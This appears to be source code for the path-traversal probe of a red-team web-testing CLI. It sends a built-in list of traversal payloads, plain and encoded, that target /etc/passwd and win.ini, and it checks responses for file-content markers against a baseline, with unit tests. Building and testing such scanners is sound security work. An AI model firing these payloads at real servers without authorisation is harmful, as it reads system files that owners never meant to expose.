//! `krafter red-team traverse` — path traversal / LFI: does a request read a file
//! the route never meant to serve? Proof is file content, not status.

use crate::config::Ctx;
use crate::{cmd, http};
use serde_json::json;
use std::path::PathBuf;

const DEFAULT_PAYLOADS: &[&str] = &[
    "../../../../../../etc/passwd",
    "..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
    "....//....//....//....//....//....//etc/passwd",
    "..%252f..%252f..%252f..%252fetc%252fpasswd",
    "/etc/passwd",
    "..\\..\\..\\..\\..\\..\\windows\\win.ini",
    "..%5c..%5c..%5c..%5cwindows%5cwin.ini",
];
/// Content no ordinary response carries.
const MARKERS: &[&str] = &["root:x:0:0", "[extensions]", "daemon:x:", "bin/bash"];
const BASELINE_VALUE: &str = "rtk-baseline-file";
const SNIPPET: usize = 400;

pub async fn run(args: Args, ctx: &Ctx) -> anyhow::Result<()> {
    let client = http::build_client(&ctx.http)?;
    let payloads =
        crate::cmd::payloads::load(&args.payloads, args.wordlist.as_deref(), DEFAULT_PAYLOADS)?;
    let spec = cmd::base_spec(ctx, "GET", &args.url, &args.headers, None)?;
    let baseline = http::send_once(&client, &spec.render("FUZZ", BASELINE_VALUE), SNIPPET).await;
    eprintln!(
        "krafter: traverse: {} payload(s) into {} (baseline {} bytes)",
        payloads.len(),
        spec.url,
        baseline.body_len
    );
    let mut findings = Vec::new();
    for payload in &payloads {
        let outcome = http::send_once(&client, &spec.render("FUZZ", payload), SNIPPET).await;
        if let Some(marker) = proves(&outcome, &baseline, args.match_substr.as_deref()) {
            findings.push(json!({
                "payload": payload, "status": outcome.status, "marker": marker,
                "body_len": outcome.body_len,
            }));
        }
    }
    let verdict = if findings.is_empty() {
        "NO TRAVERSAL"
    } else {
        "PATH TRAVERSAL"
    };
    cmd::emit(&json!({
        "tool": "traverse", "url_template": spec.url, "verdict": verdict,
        "tested": payloads.len(),
        "baseline": {"status": baseline.status, "body_len": baseline.body_len},
        "findings": findings,
    }));
    Ok(())
}

#[derive(clap::Args)]
pub struct Args {
    /// URL or path containing `{FUZZ}` where the file name goes.
    #[arg(long)]
    pub url: String,
    #[arg(long)]
    pub payloads: Option<String>,
    #[arg(long)]
    pub wordlist: Option<PathBuf>,
    #[arg(long = "header", value_name = "K: V")]
    pub headers: Vec<String>,
    /// Substring that proves the file was read (default: the built-in marker set).
    #[arg(long)]
    pub match_substr: Option<String>,
}

// What counts as proof for this probe, and what the baseline rules out.

/// Proof: the response carries file content the baseline does not.
fn proves(
    outcome: &http::Outcome,
    baseline: &http::Outcome,
    custom: Option<&str>,
) -> Option<String> {
    if !http::is_success(outcome.status) || outcome.error.is_some() {
        return None;
    }
    let markers: Vec<&str> = custom.map(|c| vec![c]).unwrap_or_else(|| MARKERS.to_vec());
    markers.iter().find_map(|marker| {
        let hit = outcome
            .body_raw
            .windows(marker.len())
            .any(|w| w == marker.as_bytes());
        let base = baseline
            .body_raw
            .windows(marker.len())
            .any(|w| w == marker.as_bytes());
        (hit && !base).then(|| (*marker).to_string())
    })
}

#[cfg(test)]
mod tests {
    use super::proves;
    use crate::http;

    fn body(status: u16, text: &str) -> http::Outcome {
        http::Outcome {
            status,
            body_len: text.len(),
            body_raw: text.as_bytes().to_vec(),
            ..Default::default()
        }
    }

    #[test]
    fn file_content_proves_it_status_does_not() {
        let base = body(200, "public file");
        assert!(proves(&body(200, "root:x:0:0:root:/root:/bin/bash"), &base, None).is_some());
        // The baseline already carries the marker: not attributable to the payload.
        assert!(proves(&body(200, "root:x:0:0"), &body(200, "root:x:0:0"), None).is_none());
        // A 200 with the ordinary body proves nothing.
        assert!(proves(&body(200, "public file"), &base, None).is_none());
        // A denied response proves nothing even if a marker leaks in an error page.
        assert!(proves(&body(403, "root:x:0:0"), &base, None).is_none());
        // The operator can name their own marker.
        assert!(proves(&body(200, "rtk-marker here"), &base, Some("rtk-marker")).is_some());
    }
}
